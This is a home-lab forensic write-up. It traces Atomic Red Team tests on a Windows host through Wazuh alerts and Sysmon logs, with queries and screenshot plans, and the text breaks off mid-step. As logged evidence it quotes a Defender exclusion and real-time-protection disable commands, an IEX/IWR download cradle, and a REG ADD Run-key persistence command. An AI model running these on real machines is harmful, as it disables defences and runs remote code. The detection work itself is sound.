# Wazuh Home Lab, Part 3b: Investigating the Attack Chain

**Author:** asil
**Investigated:** 9 December 2026
**Activity investigated:** 7 December 2026, agent-windows
**Companion file:** `wazuh_lab_part3.md` (the lab work: tuning, readiness, running the Atomic Red Team tests, coverage, next steps)

> Passwords, tokens and keys are deliberately left out. Remove or rename anything about the second SIEM (UpDive) before sharing.

---

## Contents

1. [What this document is](#1-what-this-document-is)
2. [Investigation basics](#2-investigation-basics)
3. [The attack chain at a glance](#3-the-attack-chain-at-a-glance)
4. [The attack chain, step by step](#4-the-attack-chain-step-by-step)
5. [Things that looked suspicious but weren't](#5-things-that-looked-suspicious-but-werent)
6. [Full timeline](#6-full-timeline)
7. [What we concluded](#7-what-we-concluded)
8. [What Wazuh missed or got wrong](#8-what-wazuh-missed-or-got-wrong)
9. [Investigation lessons](#9-investigation-lessons)

---

## 1. What this document is

On 7 December, three Atomic Red Team activities were run on agent-windows:
- weakening Defender;
- installing the test framework;
- testing Registry Run-key persistence.

Together they look exactly like **one attack**: an attacker at the keyboard disables antivirus, downloads tools, sets up a way back in, and then covers their tracks.

This document investigates them **as if you didn't know they were tests**. It follows the chain in the order things happened. Each step explains:
- **what happened**;
- **how we found it**: where we looked, the query, what to click;
- **the evidence**: a 📷 screenshot box right at that finding;
- **what it means**.

Only at the end does the test log come in, to decide whether it was allowed.

---

## 2. Investigation basics

Read this once before the chain. Everything later uses it.

### 2.1 The questions an investigation answers

| Question | Answered in |
|---|---|
| **What** happened? | Steps 3–13 |
| **Where**? | agent-windows (192.168.211.30), Wazuh agent 002 |
| **Who**: which account, which program? | Steps 1–2 |
| **How** did it start? | Steps 1–2 |
| **What came next, and is it still there?** | Steps 4–13 |
| **Was it allowed?** | §7 |

### 2.2 Two indexes: alerts and archives

| Index pattern | Contains | Use it for |
|---|---|---|
| `wazuh-alerts-*` | Only events that **matched a rule** (level 3+) | "What did Wazuh flag?" |
| `wazuh-archives-*` | **Every** event the agents sent | Almost all the digging, and proving something did **not** happen |

> 💡 Start in **alerts**, then dig in **archives**. Most Sysmon process starts (event 1) never become alerts; searching alerts for them finds nothing, and that looks like a real negative.

### 2.3 The fields you'll use

On Windows every field starts with `data.win.`:
- `data.win.system.*` describes **the log record**: channel, event ID, and which program *wrote* the log.
- `data.win.eventdata.*` describes **the activity**: which process, file, command.

| Field | What it is | Watch out for |
|---|---|---|
| `data.win.system.eventID` | Type of event | Sysmon: 1 process start, 3 network connection, 11 file created, 12 registry key/value created or deleted, 13 registry value set, 22 DNS lookup. Security: 4624 logon, 4688 process start. PowerShell: 4103 command, 4104 script block. Defender: 5001 protection off, 5007 setting changed |
| `data.win.eventdata.processId` | PID of the process that **did** it | — |
| `data.win.system.processID` | PID of the program that **wrote the log** | For Sysmon that's **Sysmon itself** (2852 here). For PowerShell events it *is* the PowerShell process |
| `data.win.eventdata.processGuid` | Unique ID for **one run** of a process | Safer than a PID; Windows reuses PIDs |
| `data.win.eventdata.parentProcessId` / `parentImage` | Who started the process | Follow it upward to the origin |
| `data.win.eventdata.image` | The program's full path | Stored with **double backslashes** (`C:\\Windows\\…`) |
| `data.win.eventdata.commandLine` | The exact command | Usually the most useful field |
| `data.win.eventdata.logonId` / `targetLogonId` | Logon session ID | Links a process to *how the user logged on* |
| `data.win.eventdata.utcTime` / `data.win.system.systemTime` | When it **happened** (UTC) | +5 h for local time in this lab |
| `timestamp` | When it **arrived** at Wazuh | Can be a minute later (§2.4) |

> ⚠️ **PIDs get reused.** PID 6260 was `TiWorker.exe` at 15:10 and a `cmd.exe` at 15:55. Search a PID with a narrow time window, or use `processGuid`.
>
> ⚠️ **Security 4688 PIDs are hexadecimal.** `0x430` = 1072. Type `0x430` in PowerShell to convert.

### 2.4 Two clocks

- **Event time** (`utcTime`, `systemTime`): when Windows recorded it, in UTC. Here, local = UTC + 5.
- **Arrival time** (`timestamp`, the first column in the dashboard): when Wazuh received it.

Normally they're a second apart. On 7 December, after the agent was overloaded at 15:42, events arrived **up to ~63 s late**. Two rules follow:
1. **Build timelines from event time.**
2. **The dashboard time picker filters on arrival time.** Make search windows a minute or two wider on the late side.

### 2.5 Dashboard clicks

| Task | How |
|---|---|
| Open search | ☰ → **Threat Hunting** → **Events** |
| Alerts or archives | **Index pattern** drop-down, top right |
| Set time | Calendar icon → **Absolute** → start / end → **Update** |
| Add a column | Hover the field in the left list → **+** |
| See one event in full | Expand icon at the row's start → **Table** tab |
| Top values of a field | Click the field name in the left list |

DQL basics:
- `field: value`, combined with `and` / `or` / `not`.
- Lists in brackets: `rule.id: (62152 or 62154)`.
- `*` is a wildcard.
- Not-equal is `not field: value`, never `≠`.
- Never leave placeholder text like `PASTE … HERE` in a query.

### 2.6 How to fill in the screenshot boxes

Each finding has a box like this:

> 📷 **S-00: example**
> **Index:** `wazuh-alerts-*` · **Time:** 7 Dec 2026 15:13:00 → 15:15:00
> **Query:** `agent.name: agent-windows and rule.id: (62152 or 62154)`
> **Columns / do:** which columns to add or what to expand
> **Must show:** what has to be visible
> **Replace with:** `![S-00](screenshots/S-00_example.png)`

To fill one in:
1. Run the search exactly as written.
2. Take the screenshot.
3. Save it in `screenshots/` next to this file, using the given name.
4. Delete the box and paste the `![…](…)` line in its place.

What every screenshot must follow:
- **Always** show the query bar and the time range.
- **Empty results are evidence too**; capture "No results".
- Crop out passwords, tokens and UpDive details.

### 2.7 Confidence tags

- **[Certain]**: an event shows it.
- **[Likely]**: a strong inference from several events.
- **[Guessing]**: a gap filled by assumption.

Every [Likely] below says what would make it certain.

---

## 3. The attack chain at a glance

```
09:11  ① Logs on at the console as Administrator
          │
15:13  ② Opens PowerShell from the desktop  (PID 3408 — every later step comes from this one window)
          │
15:14  ③ Blinds antivirus: excludes C:\AtomicRedTeam, then turns real-time protection off
          │
15:40  ④ Downloads and runs a script from the internet  (download cradle)
          │
15:40  ⑤ Contacts GitHub and the PowerShell Gallery
          │
15:40  ⑥ Writes tools into the folder antivirus now ignores
          │
15:41  ⑦ Runs a compiler and "hostname" (the tool checking where it is)
          │
15:42  ⑧ (The Wazuh agent overflows — some logs may be lost)
          │
15:44  ⑨ Downloaded programs are NOT run
          │
15:51  ⑩ Sets up persistence: a Run key that would start a program at every logon
          │
15:51–15:55  ⑪ The persistence never fires (no logon, no program)
          │
15:55  ⑫ Covers tracks: deletes the Run key quietly  — Wazuh does not alert on this
          │
9 Dec  ⑬ State today: key gone, program never existed
```

MITRE ATT&CK techniques along the chain:
- **T1562.001** Impair Defenses
- **T1059.001** PowerShell
- **T1105** Ingress Tool Transfer
- **T1082 / T1033** Discovery
- **T1547.001** Registry Run Keys
- **T1059.003** Windows Command Shell
- **T1070** Indicator Removal

---

## 4. The attack chain, step by step

All times are **local (UTC+5)** and are event times unless marked *(arrival)*.

### Step 1, 09:11:49: Someone logs on at the console as Administrator

**What happened:** the built-in Administrator account logged on **at the machine itself** (not remotely), with full admin rights. This session lasted all day. Everything that follows runs inside it.

**How we found it:** we worked *backwards*. Step 2 shows that the PowerShell window behind every action belongs to logon session **0x11d786**. Logon events (Security 4624) record the same number as `targetLogonId`, so we searched for it.

> 📷 **S-01: the logon**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 09:10:00 → 09:15:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 4624 and data.win.eventdata.targetLogonId: 0x11d786`
> **Columns / do:** expand the row → Table tab
> **Must show:** `targetUserName`, `targetUserSid`, `logonType`, `elevatedToken`, `targetLogonId`, `systemTime`
> **Replace with:** `![S-01](screenshots/S-01_logon.png)`

**The evidence:**

| Field | Value | Meaning |
|---|---|---|
| `systemTime` | 04:11:49Z | **09:11:49 local** |
| `targetUserName` / SID | Administrator / …-500 | The built-in admin account |
| `logonType` | **2** | Interactive, at the keyboard (10 = RDP, 3 = network) |
| `elevatedToken` | %%1842 (yes) | Full administrator rights |
| `targetLogonId` | **0x11d786** | The session ID we'll see on every later step |

**What it means:** [Certain] the actor was at the console with full rights. No remote access, no stolen network credentials. Everything they do next is possible because of this.

### Step 2, 15:13:14: PowerShell is opened from the desktop

**What happened:** six hours later, a 64-bit PowerShell window was opened from the desktop. It got **PID 3408**, and this one window is behind every step that follows.

**How we found it:**
- The Defender commands in step 3 came from PID 3408 (in PowerShell's own log).
- To learn where 3408 came from, search its **process start** (Sysmon event 1) in a narrow window, because PIDs get reused.

> 📷 **S-02: PowerShell 3408 starts, and its parent**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:13:00 → 15:13:40
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 1 and data.win.eventdata.processId: 3408`
> **Columns / do:** expand → Table tab
> **Must show:** `image`, `parentImage`, `parentProcessId`, `user`, `logonId`, `processGuid`, `utcTime`
> **Replace with:** `![S-02](screenshots/S-02_powershell_start.png)`

**The evidence:**

| Field | Value |
|---|---|
| `image` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` (64-bit) |
| `parentImage` / `parentProcessId` | `C:\Windows\explorer.exe` / 1348 |
| `user` | AGENT-WINDOWS\Administrator |
| `logonId` | **0x11d786** (the step 1 logon) |

**What it means:** [Certain] a person at the desktop opened PowerShell: the parent is `explorer.exe`, the Windows desktop. It wasn't opened by a service, by Office or by another program.

> ⚠️ **A wrong turn we took here.** Our first search was "PowerShell process starts" without a PID. The result was a **different** PowerShell:
> - 32-bit (`SysWOW64`);
> - started by `wazuh-agent.exe` as SYSTEM;
> - running `secedit /export…` at 09:10 and 09:25.
>
> That's the Wazuh agent's own security check, not the actor (see §5.2). **Always compare a result with what you already know (PID, user, 32/64-bit) before building on it.**

### Step 3, 15:14: Antivirus is blinded

**What happened:** in 7 seconds, the actor:
1. **excluded the folder `C:\AtomicRedTeam`** from Defender scanning;
2. **turned off real-time protection**;
3. a minute later, **checked** that both changes had taken effect.

#### 3a. What Wazuh showed

Three Defender alerts, all only **level 5**:

| Arrival | Rule | Description |
|---|---|---|
| 15:14:02.307 | 62154 | Antimalware platform configuration changed |
| 15:14:03.744 | 62154 | Antimalware platform configuration changed |
| 15:14:09.065 | 62152 | Antivirus real-time protection is disabled |

> 📷 **S-03: the Defender alerts**
> **Index:** `wazuh-alerts-*` · **Time:** 7 Dec 2026 15:13:00 → 15:15:00
> **Query:** `agent.name: agent-windows and rule.id: (62152 or 62154)`
> **Columns / do:** add `rule.id`, `rule.level`, `rule.description`
> **Must show:** the 3 rows
> **Replace with:** `![S-03](screenshots/S-03_defender_alerts.png)`

#### 3b. What actually changed

Never trust the rule name alone. Expand each alert and read the raw values.

**First 62154 = Defender event 5007.** The new value is:
```
HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\AtomicRedTeam = 0x0
```
→ anything put in `C:\AtomicRedTeam` is now **ignored by antivirus**.

> 📷 **S-04: the exclusion**
> **Index:** `wazuh-alerts-*` · **Time:** 7 Dec 2026 15:13:00 → 15:15:00
> **Query:** `agent.name: agent-windows and rule.id: 62154`
> **Columns / do:** expand the **15:14:02** row
> **Must show:** `data.win.system.eventID` (5007) and `data.win.eventdata.newValue`
> **Replace with:** `![S-04](screenshots/S-04_exclusion.png)`

**Second 62154 (15:14:03).** An internal Defender setting (`CoreService\SdpFeatures`) is written with no value on either side. [Likely] This is Defender's own side effect of the first change; there's no user command for it in 3c.

**62152 = Defender event 5001**: *"Real-time Protection … was disabled."* The event time is 10:14:08.336 UTC = **15:14:08.3**.

> 📷 **S-05: real-time protection off**
> **Index:** `wazuh-alerts-*` · **Time:** 7 Dec 2026 15:13:00 → 15:15:00
> **Query:** `agent.name: agent-windows and rule.id: 62152`
> **Columns / do:** expand the row
> **Must show:** `eventID` (5001), `data.win.system.message`, `systemTime`
> **Replace with:** `![S-05](screenshots/S-05_rtp_off.png)`

#### 3c. Who typed it

Defender says *what* changed, not *who*. PowerShell module logging (event **4103**) records every command, so we searched it for the same minute.

> 📷 **S-06: the commands**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:13:30 → 15:15:00
> **Query:** `agent.name: agent-windows and data.win.system.channel: "Microsoft-Windows-PowerShell/Operational" and data.win.system.eventID: 4103`
> **Columns / do:** add `data.win.system.processID`, `data.win.eventdata.payload`
> **Must show:** the 4 rows, all PID 3408
> **Replace with:** `![S-06](screenshots/S-06_commands.png)`

> 📷 **S-07: one command in full**
> **Same search** → expand one row
> **Must show:** `contextInfo`: user, Host Application, **Runspace ID**
> **Replace with:** `![S-07](screenshots/S-07_command_detail.png)`

| Time | Command |
|---|---|
| 15:13:51.709 | `Get-Date -Format "HH:mm:ss"` |
| 15:14:02.133 | `Add-MpPreference -ExclusionPath "C:\AtomicRedTeam"` |
| 15:14:08.532 | `Set-MpPreference -DisableRealtimeMonitoring True` |
| 15:14:57.629 | `Get-MpPreference \| Select-Object DisableRealtimeMonitoring, ExclusionPath` |

All four have **PID 3408**, user Administrator and Runspace **e52b2779-a00e-46c2-99e3-5f7c947fb41c**, so they were typed in one window.

**What it means:**
- [Certain] The Administrator, in PowerShell 3408, blinded antivirus on purpose: exclusion → protection off → checked. The times match Defender's to a fraction of a second.
- [Certain] **The exclusion is the more dangerous change.** It survives even if someone turns protection back on.

> 💡 For PowerShell events, `data.win.system.processID` *is* the PowerShell PID, because PowerShell writes its own log.

### Step 4, 15:40:16: A script is downloaded from the internet and run

**What happened:** after 26 quiet minutes, the same window ran:
```
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
```
- `IWR` **downloads** the script.
- `IEX` **runs** it straight from memory.

This is called a *download cradle*, and it's a favourite attacker technique because nothing is saved to disk first. Rule **91837** (level 4) flagged it.

**How we found it:**
- Step 3 ends at 15:14:57.
- A search of everything after that (alerts, `not rule.id: 67027` to hide routine process alerts) showed **nothing from 15:15 to 15:40**, then a burst at 15:40.
- PowerShell's script-block log (event **4104**) for PID 3408 shows the command.

> 📷 **S-08: the download cradle**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:40:10 → 15:40:25
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 4104 and data.win.system.processID: 3408`
> **Columns / do:** expand the row containing `IEX (IWR`
> **Must show:** `data.win.eventdata.scriptBlockText`, `data.win.system.processID` = 3408
> **Replace with:** `![S-08](screenshots/S-08_download_cradle.png)`

**What it means:** [Certain] the antivirus-blinding window is now pulling code from the internet. This is the moment the activity turns from "admin changing settings" into a recognisable intrusion pattern.

### Step 5, 15:40–15:41: It contacts GitHub and the PowerShell Gallery

**What happened:** PowerShell 3408 looked up 6 domain names and made 12 network connections in under a minute.

**How we found it:** every download starts with a DNS lookup. Sysmon event **22** records each lookup, and event **3** each connection. We filtered both to process 3408.

> 📷 **S-09: DNS lookups**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:40:00 → 15:45:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 22 and data.win.eventdata.processId: 3408`
> **Columns / do:** add `data.win.eventdata.utcTime`, `data.win.eventdata.image`, `data.win.eventdata.queryName`
> **Must show:** all 6 rows, **with** `utcTime` (your 9 Dec screenshot lacks it, so retake)
> **Replace with:** `![S-09](screenshots/S-09_dns.png)`

| Arrival | Domain | What it's for |
|---|---|---|
| 15:40:20 | `raw.githubusercontent.com` | The install script (step 4) |
| 15:40:30 | `github.com` | Tool archives |
| 15:40:30 | `codeload.github.com` | GitHub's zip downloads |
| 15:40:44 | `cdn.oneget.org` | NuGet package provider |
| 15:40:47 | `www.powershellgallery.com` | PowerShell module (powershell-yaml) |
| 15:41:05 | `devopsgallerystorage.blob.core.windows.net` | The Gallery's file storage |

Open one lookup to see the answer. `cdn.oneget.org` happened at **15:40:28.711** (it arrived 15 s later) and resolved through Microsoft's CDN to `150.171.109.198`.

> 📷 **S-10: one DNS lookup in full**
> **Same search** → expand the `cdn.oneget.org` row
> **Must show:** `processId`, `processGuid`, `queryName`, `queryResults`, `utcTime` (your 9 Dec screenshot can be used)
> **Replace with:** `![S-10](screenshots/S-10_dns_detail.png)`

Then the connections: 12 between 15:40:19 and 15:41:04 *(arrival)*. 4 show a hostname (GitHub ×3, blob storage); **8 show `-`**.

> 📷 **S-11: network connections**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:40:00 → 15:45:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 3 and data.win.eventdata.processId: 3408`
> **Columns / do:** add `utcTime`, `destinationHostname`, **`destinationIp`**, `destinationPort`
> **Must show:** all 12 rows with IPs
> **Replace with:** `![S-11](screenshots/S-11_connections.png)`

**What it means:**
- [Certain] The tools came from GitHub and Microsoft's PowerShell Gallery. No odd or unknown domain appeared.
- [Likely] The 8 unnamed connections are CDN addresses Sysmon couldn't turn into names. **To make it certain:** compare their `destinationIp` in S-11 with the `queryResults` of the lookups.

### Step 6, 15:40–15:44: Tools are written into the folder antivirus ignores

**What happened:** PowerShell 3408 wrote dozens of files. The most important group went **into `C:\AtomicRedTeam`, the folder excluded in step 3**.

**How we found it:**
- This is when Wazuh exploded: **about 90 alerts in 5 minutes**, several at **level 15** ("Executable file dropped in folder commonly used by malware").
- Reading 90 alerts one by one doesn't work, so first we looked at the *shape* of the storm, then listed every file process 3408 created and sorted them by folder.

> 📷 **S-12: the alert storm**
> **Index:** `wazuh-alerts-*` · **Time:** 7 Dec 2026 15:40:00 → 15:45:00
> **Query:** `agent.name: agent-windows`
> **Columns / do:** click `rule.id` in the left list so the top-values popup shows
> **Must show:** hit count, histogram, top rule IDs (92213, 91822, 92203, 67027)
> **Replace with:** `![S-12](screenshots/S-12_alert_storm.png)`

> 📷 **S-13: every file written by 3408**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:40:00 → 15:45:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 11 and data.win.eventdata.processId: 3408`
> **Columns / do:** add `utcTime`, `targetFilename`
> **Must show:** hit count and the first screen of paths
> **Replace with:** `![S-13](screenshots/S-13_files.png)`

The files fall into five groups:

| Group | Where | What it is |
|---|---|---|
| 1. Framework | `C:\AtomicRedTeam\invoke-atomicredteam\…` (~49 files) | The tool's PowerShell code, **in the excluded folder** |
| 2. Test library | `C:\AtomicRedTeam\atomics\…`, incl. `AtomicTest.exe` | Test programs, **unpacked** |
| 3. NuGet provider | `…\PackageManagement\ProviderAssemblies\nuget\…` | Needed to install modules (from `cdn.oneget.org`) |
| 4. Compiled helper | `…\Temp\1\nboscwlu\nboscwlu.dll` | C# compiled on the spot (step 7) |
| 5. powershell-yaml | `…\Temp\1\…\powershell-yaml\…`, then `Documents\WindowsPowerShell\Modules\powershell-yaml\…` | A module, unpacked then installed (from the Gallery) |

> 📷 **S-14: one group close up (powershell-yaml)**
> **Same search as S-13**, adding `and data.win.eventdata.targetFilename: *powershell-yaml*`
> **Must show:** the files in `Temp` *and* in `Documents\WindowsPowerShell\Modules`
> **Replace with:** `![S-14](screenshots/S-14_yaml.png)`

**What it means:**
- [Certain] Every file group matches a domain from step 5. Nothing is left unexplained.
- The level-15 alerts were about a YAML library and a compiled helper, which are real but not dangerous in themselves.
- [Certain] **The serious part:** executables were staged exactly where step 3 had told antivirus not to look. Steps 3 + 4 + 6 together are a complete "blind the defences, then bring in tools" sequence.

> 💡 Group a storm **by process**, then **by folder**. 90 alerts became five groups.

### Step 7, 15:40–15:44: It runs a compiler and `hostname`

**What happened:** PowerShell 3408 started six programs:
- `csc.exe` ×1 at ~15:40:38, the C# compiler, building the helper DLL from group 4;
- **`HOSTNAME.EXE` ×5** at 15:41:05 (×2), 15:43:38–39 (×2) and 15:44:13.

**How we found it:** Sysmon event **1**, searching for **parent** = 3408.

> 📷 **S-15: programs started by 3408**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:40:00 → 15:45:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 1 and data.win.eventdata.parentProcessId: 3408`
> **Columns / do:** add `utcTime`, `image`, `commandLine`
> **Must show:** the 6 rows
> **Replace with:** `![S-15](screenshots/S-15_children.png)`

**What it means:**
- `hostname` prints the machine's name. Attackers run it to learn where they've landed (*discovery*).
- Here, PowerShell's 4104 log shows the tool's own `Get-TargetInfo` function calling `hostname` and `whoami`.
- [Certain] So these were the **tool identifying the machine**, not someone typing discovery commands.

> ⚠️ **Our mistake on the way:** we first said these discovery alerts were *[Likely] just code text being loaded*. Sysmon 1 proved the commands really **ran**. Check every [Likely] before relying on it.

### Step 8, 15:42: The Wazuh agent overflows (some evidence may be lost)

**What happened:** not an attacker action, but it affects everything after it. The burst of activity filled the Wazuh agent's sending queue **twice**. While it was full, events could be dropped.

**How we found it:** Wazuh warns with rules **202** (queue 90% full), **203** (*queue full, events may be lost*) and **205** (back to normal).

> 📷 **S-16: queue overflow alerts**
> **Index:** `wazuh-alerts-*` · **Time:** 7 Dec 2026 15:42:00 → 15:44:00
> **Query:** `agent.name: agent-windows and rule.id: (202 or 203 or 205)`
> **Columns / do:** add `rule.id`, `rule.level`, `rule.description`
> **Must show:** the 6 rows
> **Replace with:** `![S-16](screenshots/S-16_queue_full.png)`

> 📷 **S-17: one 203 in full**
> **Same search** → expand a 203 row
> **Must show:** `rule.description` and `full_log` (`wazuh: Agent buffer: 'full'.`) (your 9 Dec screenshot can be used)
> **Replace with:** `![S-17](screenshots/S-17_203_detail.png)`

| Arrival | Rule | Level | Meaning |
|---|---|---|---|
| 15:42:17 | 202 | 7 | 90% full |
| 15:42:17.536 | **203** | 9 | **Full: events may be lost** |
| 15:42:44 | 205 | 3 | Back to normal |
| 15:42:57 | 202 | 7 | 90% full |
| 15:42:57.087 | **203** | 9 | **Full again** |
| 15:43:20 | 205 | 3 | Back to normal |

**What it means:**
- [Certain] For about **50 seconds**, "no results" doesn't prove "didn't happen".
- [Certain] Afterwards the agent stayed behind. Events from 15:51 arrived **about a minute late**, which is why later search windows are set later.

> 💡 An attacker can flood an agent **on purpose** to hide in the gap. A 203 during an incident is a finding by itself.

### Step 9, 15:44 onwards: The downloaded programs are not run

**What happened:** nothing. The executables from step 6 were unpacked but **never executed**.

**How we found it:** proving that something *didn't* happen needs two independent logs: Sysmon event 1 *and* Windows' own Security 4688. We covered the whole period from 7 Dec 15:00 to now.

> 📷 **S-18: no execution (Sysmon)**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:00:00 → 9 Dec 2026 (now)
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 1 and data.win.eventdata.image: *AtomicRedTeam*`
> **Must show:** "No results"
> **Replace with:** `![S-18](screenshots/S-18_no_exec_sysmon.png)`

> 📷 **S-19: no execution (Security 4688)**
> **Index:** `wazuh-alerts-*` · **Time:** 7 Dec 2026 15:00:00 → 9 Dec 2026 (now)
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 4688 and data.win.eventdata.newProcessName: *AtomicRedTeam*`
> **Must show:** "No results"
> **Replace with:** `![S-19](screenshots/S-19_no_exec_4688.png)`

**What it means:**
- [Certain] The tools were staged, not used.
- [Likely] This holds even with the step 8 gap: two separate logs, a whole day, and both are empty.

### Step 10, 15:51: Persistence: a Run key is planted

**What happened:** the actor made sure a program would **start automatically every time Administrator logs on**, by adding a value to the registry *Run* key:
```
HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
    "Atomic Red Team" = C:\Path\AtomicRedTeam.exe
```
This is *persistence*: a way back in after a reboot.

#### 10a. Nothing persisted before this

First we checked that the install (steps 4–9) hadn't already created persistence. We looked at the three common methods: Run keys, scheduled tasks (4698) and new services (7045).

> 📷 **S-20: no Run key before 15:51**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:40:00 → 15:51:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: (12 or 13) and data.win.eventdata.targetObject: *CurrentVersion*Run*`
> **Must show:** "No results"
> **Replace with:** `![S-20](screenshots/S-20_no_runkey_before.png)`

> 📷 **S-21: no scheduled task or service**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:40:00 → 15:51:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: (4698 or 7045)`
> **Must show:** "No results"
> **Replace with:** `![S-21](screenshots/S-21_no_task_service.png)`

> 💡 Use `*CurrentVersion*Run*`, not `*CurrentVersion\\Run*`. The doubled backslashes stored in paths break the second form.

#### 10b. The alerts

> 📷 **S-22: the persistence alerts**
> **Index:** `wazuh-alerts-*` · **Time:** 7 Dec 2026 15:52:30 → 15:57:00 *(arrival window, about a minute after the events)*
> **Query:** `agent.name: agent-windows and rule.id: (91822 or 92052 or 92041 or 92302)`
> **Columns / do:** add `rule.id`, `rule.level`, `rule.description`, `data.win.eventdata.utcTime`
> **Must show:** all rows, with the `utcTime` column next to the arrival time
> **Replace with:** `![S-22](screenshots/S-22_persistence_alerts.png)`

| Arrival | Rule | Level | Description |
|---|---|---|---|
| 15:52:44 | 91822 | 12 | PowerShell `Invoke-Command` (the tool running the test) |
| 15:52:52.683 | 92052 | 4 | Command prompt started by an abnormal process (PowerShell → cmd) |
| 15:52:52.699 | 92041 | 10 | Value added to registry key has Base64-like pattern (misleading; see §5.3) |
| 15:52:52.731 | **92302** | 6 | **Registry entry to be executed on next logon modified using reg.exe** |

#### 10c. The registry write itself

> 📷 **S-23: the Run key write**
> **Same search as S-22** → expand the **92302** row
> **Must show:** `eventType`, `targetObject`, `details`, `image`, `processId`, `user`, `utcTime`, `ruleName`, `rule.mitre.id`
> **Replace with:** `![S-23](screenshots/S-23_runkey_write.png)`

| Field | Value |
|---|---|
| `eventID` / `eventType` | 13 / SetValue |
| `targetObject` | `HKU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Run\Atomic Red Team` |
| `details` | `C:\Path\AtomicRedTeam.exe`, **what would start at logon** |
| `image` / `processId` | `C:\Windows\System32\reg.exe` / 2360 |
| `utcTime` | 10:51:50.346 = **15:51:50 local** (arrived 15:52:52) |
| `ruleName` | `technique_id=T1060` (Sysmon's old MITRE number; now T1547.001) |

#### 10d. How `reg.exe` was started

`reg.exe` is a normal Windows tool, so what matters is who started it. One search finds both the planting **and** the later cleanup (step 12).

> 📷 **S-24: the process chain**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:52:40 → 15:57:00 *(arrival window)*
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 1 and (data.win.eventdata.image: *reg.exe or data.win.eventdata.image: *cmd.exe)`
> **Columns / do:** add `utcTime`, **`data.win.eventdata.processId`**, `parentProcessId`, `commandLine`
> **Must show:** the 4 rows
> **Replace with:** `![S-24](screenshots/S-24_process_chain.png)`

| Event time | Process (PID) | Parent | Command |
|---|---|---|---|
| ~15:51:50 | `cmd.exe` **5460** | 3408 | `"cmd.exe" /c REG ADD "HKCU\…\Run" /V "Atomic Red Team" /t REG_SZ /F /D "C:\Path\AtomicRedTeam.exe"` |
| 15:51:50 | `reg.exe` 2360 | **5460** | `REG ADD … /D "C:\Path\AtomicRedTeam.exe"` |
| 15:55:54.462 | `cmd.exe` **6260** | 3408 | `"cmd.exe" /c REG DELETE "HKCU\…\Run" /V "Atomic Red Team" /f >nul 2>&1` |
| 15:55:54 | `reg.exe` 1072 | **6260** | `REG DELETE … /f` |

> ⚠️ **The column trap we fell into:** our first screenshot of this search showed `2852` on every row. That was `data.win.system.processID`, which is **Sysmon's own PID**. The process's PID is `data.win.eventdata.processId`.

#### 10e. What ran just before

A few seconds before an action often shows preparation, so we searched `whoami.exe`.

> 📷 **S-25: `whoami` before each step**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:52:00 → 15:57:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 1 and data.win.eventdata.image: *whoami.exe`
> **Columns / do:** add `utcTime`, `processId`, `parentProcessId`
> **Must show:** 3 rows, all parent 3408
> **Replace with:** `![S-25](screenshots/S-25_whoami.png)`

The three runs: 15:51:14 (PID 2468), **15:51:49.990** (PID 5368, 0.3 s before the Run key), and **15:55:54.177** (PID 556, 0.3 s before the cleanup).

**What it means:**
- [Certain] The same window (3408) planted persistence through `cmd` → `reg`:
  ```
  explorer.exe (1348)
   └─ powershell.exe 3408   (session 0x11d786)
       ├─ whoami.exe 5368                         15:51:49.990
       └─ cmd.exe 5460 /c REG ADD …
           └─ reg.exe 2360 → Run key SET          15:51:50.346
  ```
- [Likely] The `whoami` runs are the tool's `Get-TargetInfo` (as in step 7). An attacker would check "who am I?" the same way (T1033).

### Step 11, 15:51:50 → 15:55:54: The persistence never fires

**What happened:** nothing, which is the point of this step. A Run key only works if someone **logs on** and the program **exists and runs**. We checked each separately.

**Did anyone log on while the key existed?** Logon types 2 (console), 10 (RDP), 11 (cached).

> 📷 **S-26: no logon**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:51:50 → 15:57:00
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 4624 and data.win.eventdata.logonType: (2 or 10 or 11)`
> **Must show:** "No results"
> **Replace with:** `![S-26](screenshots/S-26_no_logon.png)`

**Did `AtomicRedTeam.exe` ever run?**

> 📷 **S-27: the program never ran**
> **Index:** `wazuh-archives-*` · **Time:** 7 Dec 2026 15:00:00 → 9 Dec 2026 (now)
> **Query:** `agent.name: agent-windows and data.win.system.eventID: 1 and data.win.eventdata.image: *AtomicRedTeam.exe`
> **Must show:** "No results"
> **Replace with:** `![S-27](screenshots/S-27_no_payload.png)`

**What it means:** [Certain] no logon happened and the program never ran, so the persistence **was set but never fired**. Step 13 shows the program doesn't even exist.

### Step 12, 15:55:54: Tracks are covered: the Run key is deleted, and Wazuh says nothing

**What happened:** four minutes after planting it, the same window **deleted** the Run key, with output hidden (`>nul 2>&1`). The chain mirrors step 10:
```
powershell.exe 3408
